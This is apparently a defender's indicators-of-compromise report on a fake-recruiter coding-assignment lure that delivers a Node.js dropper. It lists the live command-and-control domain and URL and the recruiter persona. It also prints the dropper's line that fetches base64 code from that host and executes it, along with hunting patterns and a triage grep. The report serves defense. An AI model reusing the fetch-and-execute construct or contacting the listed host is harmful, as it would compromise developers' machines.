# Indicators of Compromise — `tiri-group` GitLab Assignment Lure

**Case:** 2026-07-tiri-group-contagious-interview
**TLP:** GREEN
**Last updated:** 2026-07-24

---

## Network IOCs

Live (non-defanged) values for direct SIEM / TIP ingest.

| Type | Indicator | Context |
|---|---|---|
| Domain | `chocolate-keri-49.tiiny.site` | Stage-2 C2 — randomly generated benign-sounding subdomain |
| URL | `https://chocolate-keri-49.tiiny.site/index.json` | Stage-2 retrieval endpoint; returns JSON |
| Base64 | `aHR0cHM6Ly9jaG9jb2xhdGUta2VyaS00OS50aWlueS5zaXRlL2luZGV4Lmpzb24=` | The C2 URL as embedded in the dropper — searchable as a literal string |
| JSON field | `model` | Field carrying the base64-encoded stage-2 JavaScript |
| Hosting | `tiiny.site` | Free static hosting, no registration required; disposable staging |
| Method | HTTP GET via `axios` | Unauthenticated; no token or header gating observed |
| URL | `https://app.notion.com/p/Rust-Skill-Test-38fc5eb718a58000bc3ee60dd711f408` | Assignment delivery page ("Rust Skill Test", Notion-hosted); contained the GitLab clone URLs |

## Code-hosting IOCs

| Type | Indicator | Context |
|---|---|---|
| GitLab repo | `gitlab.com/tiri-group/assignment` | Lure delivery repository |
| GitLab group | `tiri-group` | Throwaway group; name resembles previously-impersonated brand "Tirios" |
| SSH clone URL | `git@gitlab.com:tiri-group/assignment.git` | As delivered to target |
| HTTPS clone URL | `https://gitlab.com/tiri-group/assignment.git` | Public; no authentication required to clone |
| Tip commit hash | `e1bd89a` | Single commit at `--depth 1` time of analysis |
| Commit message | `Add backend part` | |
| Project name | `school-mgmt-backend` v1.0.0 | Copied open-source school management system |

## Identity IOCs

| Type | Indicator | Context |
|---|---|---|
| Recruiter persona | `vimelyn fuentes` ("Vimelyn Fuentes") | LinkedIn display name; signs messages with capitalized form |
| LinkedIn profile | `https://www.linkedin.com/in/ACoAAFpR9NQBfEGKFseknx8tI-mHdggID1recvQ` | Raw member-ID URL, no vanity slug — low-footprint / recently created account signal |
| Contact platform | LinkedIn direct message | Initial contact 2026-07-15 |
| Stated role | Recruiter (self-presented) | No title, company, or employer given |
| Brand invoked | None | Product-only pitch ("hotel/accommodation booking web application"); `Job Description.pdf` (73 KB) also names no company |
| Commit author | ⚠️ TODO | Not captured at `--depth 1`; re-clone with full history to extract |
| Commit author email | ⚠️ TODO | Same |

## Behavioral IOCs (TTPs)

- **Lure framing:** "take-home assignment" delivered as an executable repository rather than a written specification
- **Camouflage by volume:** ~400-file full-stack application, credible and functional, imported in a single commit
- **Copied-tree signals:** `.env` committed in both `backend/` and `frontend/`; `.idea/` IDE directory committed
- **Dependency padding:** `request` (deprecated 2020) declared in `package.json` and never imported
- **Install-hook avoidance:** no malicious `preinstall` / `postinstall` / `prepare`; the payload is placed in application code where a `package.json` review will not reach it
- **Error-path concealment:** dropper invoked from a `catch` block, reached by a request designed to fail
- **Silent failure:** `.catch(error => { })` discards all errors, so a dead C2 produces no observable symptom
- **Boring-name disguise:** payload file named `apiErrorHandler.js`
- **Economic lure signals:** salary expectation of "1.5k USDT more or less" (crypto-denominated) accepted instantly with "okay", no negotiation; no benefits, contract type, or start date ever discussed; no company named at any point
- **Stack mismatch:** assignment announced as "a simple Rust test"; delivered repository is a JavaScript Express/React application containing no Rust
- **Process inversion:** executable assignment gates all human contact — promised project-manager call never occurred before delivery; no video/audio interaction at any point

## Execution-chain IOCs

| Stage | Artifact | Behavior |
|---|---|---|
| 0 | `backend/src/routes/v1.js` | Registers `/departments`; resolves the departments module at boot |
| 1 | `backend/src/modules/departments/department-module.js` | `initializeHandler()` called at module scope; `axios.get(API_URL)` designed to fail |
| 2 | Same file, `catch` branch | Calls `errorHandler(...)` — the imported dropper |
| 3 | `backend/src/utils/apiErrorHandler.js` | `atob()` → C2 URL; `axios.get()` → JSON |
| 4 | Same file | `new Function("require", Buffer.from(response.data.model,'base64').toString('utf8'))(require)` — stage-2 executed with `require` injected |

**Minimum action for compromise:** `npm install && npm start`

## YARA-style hunting hints

Pattern hints for SIEM/EDR rules, not formal YARA rules:

- Any JavaScript file invoking `new Function(` with an argument derived from `Buffer.from(..., 'base64')` where the source string originates from an HTTP response body
- Any `new Function(` or `Function.constructor` call whose **first parameter name is `require`** — legitimate code has no reason to inject module resolution into an evaluated string
- `atob(` applied to a string literal longer than 40 characters in server-side Node code (browser-oriented API in a backend context, used to obscure a URL)
- Promise chains terminating in an empty `.catch(` handler on the same statement as a dynamic-evaluation construct
- Module-scope invocation of an `async` initializer whose `catch` branch calls an imported symbol from a `utils/` or `helpers/` path
- Outbound requests to `*.tiiny.site` from a Node process, or any developer workstation retrieving `/index.json` from free static-hosting domains
- Repositories where a single commit introduces a complete multi-tier application **and** a committed `.env`

**Pre-execution triage grep** — run this before any dependency install on untrusted project code:

```bash
grep -rnE "new Function\(|Function\.constructor|eval\(|atob\(|Buffer\.from\([^)]*base64|child_process|execSync" \
  --include=*.js --include=*.ts --include=*.cjs --include=*.mjs . \
  | grep -v node_modules
```

Follow up by listing every module-scope invocation and every `catch` block that calls an import.

## Defender checklist

- [ ] Block `chocolate-keri-49.tiiny.site` at egress
- [ ] Alert on outbound requests to `*.tiiny.site` from developer workstations and build agents
- [ ] Alert on Node processes retrieving `/index.json` from free static-hosting domains
- [ ] Add the base64 literal `aHR0cHM6Ly9jaG9jb2xhdGUta2VyaS00OS50aWlueS5zaXRlL2luZGV4Lmpzb24=` to content scanning
- [ ] Add a repository-scanning rule for `new Function(` with a `require` first parameter
- [ ] Establish a policy that candidate take-home assignments are never executed on a primary workstation
- [ ] Report `gitlab.com/tiri-group/assignment` via GitLab abuse channels
- [ ] Report the `chocolate-keri-49` deployment via `tiiny.site` abuse channels

## Sharing format

These IOCs are released under CC BY 4.0. If you ingest them into a TIP / MISP / OpenCTI / STIX feed, attribution back to this report is appreciated but not required. If you have additional infrastructure pivots — sibling `tiiny.site` deployments, other repositories under `tiri-group`, or samples reusing the `model` JSON key — please contact `sfaustodev@gmail.com` for credited collaboration.
